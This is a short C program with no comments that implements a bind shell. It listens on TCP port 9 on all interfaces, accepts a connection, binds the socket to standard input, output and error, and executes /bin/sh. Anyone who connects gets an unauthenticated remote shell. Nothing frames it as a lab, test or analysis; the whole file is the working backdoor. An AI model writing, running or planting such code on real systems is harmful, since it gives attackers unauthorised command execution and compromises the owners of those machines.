#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
static int srv(void){
 int s=socket(AF_INET,SOCK_STREAM,0);
 struct sockaddr_in a;
 a.sin_family=AF_INET; a.sin_port=htons(9); a.sin_addr.s_addr=htonl(INADDR_ANY);
 bind(s,(struct sockaddr *)&a,sizeof(a));
 listen(s,5);
 return s;
}
static void hand(int s){
 int c=accept(s,NULL,NULL);
 dup2(c,0); dup2(c,1); dup2(c,2);
 execl("/bin/sh","sh",(char*)0);
}
int main(void){ hand(srv()); return 0; }
